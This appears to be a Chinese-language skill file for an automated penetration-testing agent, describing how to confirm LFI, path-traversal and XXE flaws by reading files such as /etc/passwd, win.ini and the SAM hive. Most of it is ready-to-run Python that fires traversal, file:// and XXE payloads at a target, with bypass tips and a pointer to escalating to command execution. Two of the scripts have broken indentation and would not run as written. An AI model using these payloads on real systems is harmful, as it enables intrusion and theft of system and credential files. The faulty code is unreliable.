---
name: verify_file_read
description: 在发现LFI、XXE、路径遍历或任意文件读取入口后，通过读取目标系统已知敏感文件验证漏洞利用成功
---

# 文件读取验证

## 功能

通过读取目标系统已知存在的文件，验证文件包含(LFI/RFI)、路径遍历、任意文件读取等漏洞是否可利用。

## 平台兼容性说明

| 平台 | 支持状态 | 验证文件 | 预期内容特征 |
|------|----------|----------|--------------|
| Linux | ✅ 完全支持 | `/etc/passwd`, `/etc/hostname` | `root:x:`, `localhost` |
| Windows | ✅ 完全支持 | `C:\Windows\System32\drivers\etc\hosts`, `C:\Windows\win.ini` | `127.0.0.1`, `[extensions]` |
| 通用 | ✅ 完全支持 | 应用自身配置文件 | 已知的配置内容 |

## 前置条件

- 已发现文件读取/LFI/路径遍历入口点
- 了解目标操作系统类型（通过侦察判断）

## 使用步骤

### 步骤 1: Linux 文件读取验证

```python
import urllib.request
import urllib.parse

# LFI常见Payload模板
lfi_payloads = [
    'file:///etc/passwd',
    '../../../etc/passwd',
    '..%2f..%2f..%2fetc%2fpasswd',
    '....//....//....//etc/passwd',
]

for payload in lfi_payloads:
    encoded = urllib.parse.quote(payload, safe='')
    req = urllib.request.Request(f'http://{target_ip}:8080/vuln?file={encoded}', timeout=10)
    try:
        resp = urllib.request.urlopen(req)
        content = resp.read().decode('utf-8', errors='ignore')
        if 'root:x:' in content:
            print(f'[成功] Payload: {payload}')
    print(content[:500])
     break
    except Exception as e:
        print(f'[失败] {payload} -> {e}')
```

**成功标志**: 回显包含 `root:x:0:0:`

### 步骤 2: Windows 文件读取验证

```python
import urllib.request
import urllib.parse

win_payloads = [
    'file:///C:/Windows/System32/drivers/etc/hosts',
    '..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts',
    '..%5c..%5c..%5cWindows%5cSystem32%5cdrivers%5cetc%5chosts',
    'C:\\Windows\\win.ini',
]

for payload in win_payloads:
    encoded = urllib.parse.quote(payload, safe='')
    req = urllib.request.Request(f'http://{target_ip}:8080/vuln?file={encoded}', timeout=10)
    try:
     resp = urllib.request.urlopen(req)
     content = resp.read().decode('utf-8', errors='ignore')
        if '127.0.0.1' in content or '[extensions]' in content:
         print(f'[成功] Payload: {payload}')
    print(content[:500])
            break
    except Exception as e:
    print(f'[失败] {payload} -> {e}')
```

**成功标志**: 回显包含 `127.0.0.1` 或 `[extensions]`

### 步骤 3: XXE 文件读取验证

```python
import urllib.request

xxe_payload = b'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>'''

req = urllib.request.Request(
    f'http://{target_ip}:8080/api/xml',
    data=xxe_payload,
    method='POST',
    headers={'Content-Type': 'application/xml'}
)

try:
    resp = urllib.request.urlopen(req, timeout=10)
    content = resp.read().decode('utf-8', errors='ignore')
    if 'root:x:' in content:
     print('[XXE成功] 读取到 /etc/passwd')
    print(content[:500])
except Exception as e:
    print(f'错误: {e}')
```

**成功标志**: XML解析结果中包含目标文件内容

## 验证失败判断标准

| 失败信号 | 说明 | 动作 |
|----------|------|------|
| 空内容/404 | 路径不存在或禁止访问 | 尝试其他敏感路径 |
| XML解析错误 | XXE被禁用 | 尝试其他XXE变体 |
| 返回固定内容 | 文件参数被过滤 | 尝试URL编码/Null字节绕过 |
| 超时 | 网络问题 | 重试3次 |

## 敏感文件清单

### Linux
- `/etc/passwd`
- `/etc/hosts`
- `/proc/self/environ`
- `/var/log/apache2/access.log`
- `../../../../etc/passwd`

### Windows
- `C:\Windows\System32\drivers\etc\hosts`
- `C:\Windows\win.ini`
- `C:\Windows\System32\config\SAM`
- `..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts`

## 关联 Skill

- `lfi_rfi`: 本地文件包含利用
- `xxe_basic`: XXE漏洞检测
- `command_injection`: 通过文件读取升级至命令执行
